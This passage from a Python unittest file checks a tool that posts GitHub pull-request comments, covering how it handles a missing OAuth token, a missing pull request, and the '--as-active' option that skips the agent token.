        self.assertIn('no oauth token found', result.stderr)
        self.assertNotIn(['pr', 'comment'], [c['argv'][:2] for c in calls])

    def test_a_missing_pull_request_is_not_blamed_on_the_account(self):
        result, calls = self.post(mode='no-pr')
        self.assertEqual(result.returncode, 2)
        self.assertIn('not found with the active account either', result.stderr)
        self.assertIn('logged in to github.com', result.stderr)

    def test_as_active_skips_the_agent_token(self):
        result, calls = self.post('--as-active', mode='404')
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual([c['argv'][:2] for c in calls], [['pr', 'comment']])
        self.assertFalse(calls[0]['agent_token'])


if __name__ == '__main__':
    unittest.main()
